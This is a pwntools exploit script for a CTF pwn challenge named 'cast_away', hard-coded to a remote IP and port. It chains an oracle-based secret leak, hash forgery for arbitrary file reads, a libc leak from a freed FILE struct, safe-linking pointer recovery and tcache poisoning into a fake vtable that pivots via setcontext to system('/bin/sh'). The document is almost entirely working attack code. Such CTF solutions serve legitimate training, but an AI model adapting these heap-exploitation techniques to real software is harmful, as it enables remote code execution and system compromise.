#!/usr/bin/env python3
"""cast_away - LMC Advanced CTF (Mekong Lance) PWN #2

Exploit chain
-------------
1.  UNLOCK is a 64-bit number-guessing game with a 100-guess budget -> binary
    search (<= 64 guesses) to pass the lock.
2.  PROBE is a Hamming-distance oracle (64 - popcount(secret ^ guess)) with a
    100-probe budget.  It leaks the *export-hash* secret (a different random
    value than the UNLOCK target) in 65 probes.
3.  The survey document (8 qwords editable via EDIT, copied into the .bss DOC
    array on every mode switch) is abused to place an arbitrary path string in
    .bss.  Pointing the Export std::string at it and recomputing the integrity
    hash (FNV1a of path/size/word40 ^ secret) lets RUN open any readable file.
    Running a path outside /srv/survey/exports is redacted, but it sets the
    office-ledger flag that unlocks the heap notes (the report only says
    "redacted", still a designed gate).
4.  NOTES: fclose() leaves a freed FILE struct (malloc 0x1d8, chunk 0x1e0) in
    tcache[0x1e0]; its vtable @+0xd8 is _IO_file_jumps -> libc base.
    Notes 8/9/10 of a 14-note batch are contiguous chunks from the top; freeing
    them exposes safe-linked tcache fds, from which the heap addresses are
    recovered exactly.
5.  Poison tcache[0x1e0] so the next two NOTE_NEW calls return a chunk and then
    pie+0x80f0 (the live Export object in .bss).  The fake object builds a
    ucontext: vtable -> [setcontext], rdi="/bin/sh", rcx=system, rsp=.bss.
    SWITCH performs the virtual destructor call -> setcontext -> system().
6.  Shell: cat /run/challenge/flag.

Verified against 47.131.225.172:19602 (Debian 12, glibc 2.36-9+deb12u14).
"""
import argparse
import re
import struct
import sys
import time

from pwn import context, log, process, remote

context.log_level = 'error'
MASK = (1 << 64) - 1

DEFAULT_HOST = '47.131.225.172'
DEFAULT_PORT = 19602
PROMPT = b'castaway> '
NOTE_SZ = 0x1d8          # malloc size of the FILE struct -> 0x1e0 chunk
NOTE_STRIDE = 0x1e0
NOTE_BATCH = 14          # > tcache_count + 1: last notes come from the top
CONTIG_TRIO = (8, 9, 10) # indices of the batch that are contiguous top chunks

# Debian bookworm glibc 2.36-9+deb12u14 (the LMC pwn container)
LIBC_IO_FILE_JUMPS = 0x1d05e0
LIBC_SYSTEM = 0x4c490
LIBC_SETCONTEXT = 0x40fe0
LIBC_BINSH = 0x197031


def fnv1a(data):
    h = 0xcbf29ce484222325
    for b in data:
        h = ((h ^ b) * 0x100000001b3) & MASK
    return h


def pack_q(x):
    return struct.pack('<Q', x & MASK)


def export_hash(path, size, word40, secret):
    return fnv1a(path) ^ fnv1a(pack_q(size)) ^ fnv1a(pack_q(word40)) ^ secret


class Session:
    def __init__(self, host, port, binary=None, timeout=15):
        self.p = process(binary) if binary else remote(host, port)
        self.timeout = timeout
        self.p.recvuntil(PROMPT, timeout=timeout)

    def cmd(self, line):
        self.p.sendline(line.encode() if isinstance(line, str) else line)
        return self.p.recvuntil(PROMPT, timeout=self.timeout)[:-len(PROMPT)].decode(
            errors='replace').strip()

    def edit(self, idx, value):
        r = self.cmd('EDIT %d %016x' % (idx, value & MASK))
        m = re.search(r'previous=([0-9a-f]+)', r)
        if not m:
            raise RuntimeError('EDIT %d: %r' % (idx, r))
        return int(m.group(1), 16)

    def note_new(self, size):
        r = self.cmd('NOTE_NEW %d' % size)
        m = re.search(r'note (\d+) created', r)
        if not m:
            raise RuntimeError('NOTE_NEW: ' + r)
        return int(m.group(1))

    def note_free(self, idx):
        r = self.cmd('NOTE_FREE %d' % idx)
        if 'freed' not in r:
            raise RuntimeError('NOTE_FREE: ' + r)

    def note_write(self, idx, off, value):
        r = self.cmd('NOTE_WRITE %d %d %016x' % (idx, off, value & MASK))
        if 'wrote note' not in r:
            raise RuntimeError('NOTE_WRITE: ' + r)

    def note_read(self, idx, off):
        r = self.cmd('NOTE_READ %d %d' % (idx, off))
        m = re.search(r'= ([0-9a-f]+)', r)
        if not m:
            raise RuntimeError('NOTE_READ: ' + r)
        return int(m.group(1), 16)


def unlock(s):
    lo, hi = 0, MASK
    while lo <= hi:
        mid = (lo + hi) // 2
        r = s.cmd('UNLOCK %016x' % mid)
        if 'equal' in r:
            return
        if 'higher' in r:
            lo = mid + 1
        elif 'lower' in r:
            hi = mid - 1
        else:
            raise RuntimeError('UNLOCK: ' + r)
    raise RuntimeError('unlock failed')


def recover_hash_secret(s):
    base = int(re.search(r'similarity (\d+)',
                         s.cmd('PROBE %016x' % 0)).group(1))
    secret = 0
    for i in range(64):
        sim = int(re.search(r'similarity (\d+)',
                            s.cmd('PROBE %016x' % (1 << i))).group(1))
        if sim > base:
            secret |= 1 << i
    return secret


def setup_and_leak(s, secret, redact_path):
    """SURVEY/SWITCH/PREPARE, leak PIE, then redacted RUN of an outside path.

    Returns (pie, RUN response)."""
    s.cmd('SURVEY')
    s.cmd('SWITCH')
    s.cmd('PREPARE_EXPORT readme.txt')

    counter = s.edit(7, 0)               # +0x40
    leak5 = s.edit(5, 0)                 # counter ^ (PIE + 0x8080)
    pie = (leak5 ^ counter) - 0x8080
    heap_a = s.edit(0, 0)                # std::string data pointer
    log.info('PIE base = %#x', pie)

    # Write the outside path into the 8 survey qwords, then SWITCH: the save
    # path copies them into the .bss DOC array (PIE + 0x8080).
    blob = redact_path.ljust(64, b'\0')
    words = [int.from_bytes(blob[i:i + 8], 'little') for i in range(0, 64, 8)]
    s.edit(0, heap_a)                  # keep the std::string destructor safe
    s.cmd('SURVEY')
    for i, w in enumerate(words):
        s.edit(i, w)
    s.cmd('SWITCH')
    s.cmd('PREPARE_EXPORT readme.txt')

    size, word40 = 0x1000, 0
    s.edit(0, pie + 0x8080)
    s.edit(1, len(redact_path))
    s.edit(4, size)
    s.edit(7, word40)
    s.edit(6, export_hash(redact_path, size, word40, secret))
    r = s.cmd('RUN')
    if 'redacted' not in r:
        raise RuntimeError('expected a redacted RUN, got: %r' % r)
    return pie, r


def solve_remote(host, port):
    s = Session(host, port)
    unlock(s)
    secret = recover_hash_secret(s)
    log.info('export-hash secret = %016x', secret)

    pie, _ = setup_and_leak(s, secret, b'/run/challenge/flag')

    # --- notes: leak libc, recover heap addresses ---------------------------
    ids = [s.note_new(NOTE_SZ) for _ in range(NOTE_BATCH)]
    file_jumps = None
    for i in ids[:8]:
        v = s.note_read(i, 0xd8)   # _IO_file_jumps in a freed FILE struct
        if v > 0x700000000000:
            file_jumps = v
            break
    if not file_jumps:
        raise RuntimeError('no libc leak from FILE struct')
    libc = file_jumps - LIBC_IO_FILE_JUMPS
    if (file_jumps & 0xfff) != (LIBC_IO_FILE_JUMPS & 0xfff):
        log.warning('libc fingerprint 0x%x looks different', file_jumps & 0xfff)
    log.info('libc base = %#x', libc)

    trio = [ids[i] for i in CONTIG_TRIO]
    for i in trio:
        s.note_free(i)
    s0, s1, s2 = [s.note_read(i, 0) for i in trio]   # safe-linked tcache fds
    candidates = []
    for low in range(0x1000):
        a0 = (s0 << 12) | low
        if a0 ^ ((a0 + NOTE_STRIDE) >> 12) != s1:
            continue
        if (a0 + NOTE_STRIDE) ^ ((a0 + 2 * NOTE_STRIDE) >> 12) != s2:
            continue
        candidates.append(a0)
    if len(candidates) != 1:
        raise RuntimeError('heap solve ambiguous/failed: %r' % candidates)
    addr0 = candidates[0]
    addr2 = addr0 + 2 * NOTE_STRIDE
    log.info('heap chunk addresses = %#x / %#x', addr0, addr2)

    # --- tcache poison -> fake object at the live Export object ------------
    target = pie + 0x80f0
    s.note_write(trio[2], 0, target ^ (addr2 >> 12))
    s.note_new(NOTE_SZ)                    # pops the real chunk
    fake_id = s.note_new(NOTE_SZ)          # pops pie+0x80f0
    log.info('fake Export object note id = %d', fake_id)

    fake_vtable = target + 0x160
    system = libc + LIBC_SYSTEM
    setcontext = libc + LIBC_SETCONTEXT
    binsh = libc + LIBC_BINSH
    # NOTE: fake_id's own ledger slot lands on target+0x128, so the sigmask
    # write must be last (it zeroes that ledger entry).
    writes = [
        (0x00, fake_vtable),
        (0x68, binsh),              # rdi
        (0x70, 0),                  # rsi
        (0x78, 0),                  # rbp
        (0x80, target),             # rbx + DAT_00108170 (this pointer)
        (0x88, 0),                  # rdx + DAT_00108178
        (0xa0, pie + 0x8ef8),       # rsp
        (0xa8, system),             # pushed -> ret target
        (0xe0, pie + 0x8d00),       # fldenv pointer
        (0x160, setcontext),        # fake vtable[0]
        (0x128, 0),                 # rt_sigprocmask mask (write last)
    ]
    for off, val in writes:
        s.note_write(fake_id, off, val)

    # --- trigger the virtual destructor call ------------------------------
    s.p.sendline(b'SWITCH')
    time.sleep(0.4)
    s.p.sendline(b'cat /run/challenge/flag; echo __DONE__')
    time.sleep(0.4)
    try:
        out = s.p.recv(timeout=6).decode(errors='replace')
    except Exception:
        out = ''
    s.p.close()
    m = re.search(r'LMC\{[^}\r\n]*\}', out)
    return m.group(0) if m else None


def main():
    ap = argparse.ArgumentParser(description='cast_away exploit')
    ap.add_argument('--host', default=DEFAULT_HOST)
    ap.add_argument('--port', type=int, default=DEFAULT_PORT)
    ap.add_argument('--retries', type=int, default=3)
    args = ap.parse_args()

    for attempt in range(1, args.retries + 1):
        try:
            flag = solve_remote(args.host, args.port)
        except Exception as e:  # noqa: BLE001 - retry on heap/allocator drift
            log.warning('attempt %d failed: %s', attempt, e)
            continue
        if flag:
            print('[+] FLAG: %s' % flag)
            return 0
        log.warning('attempt %d produced no flag', attempt)
    print('[-] exploit failed')
    return 1


if __name__ == '__main__':
    sys.exit(main())
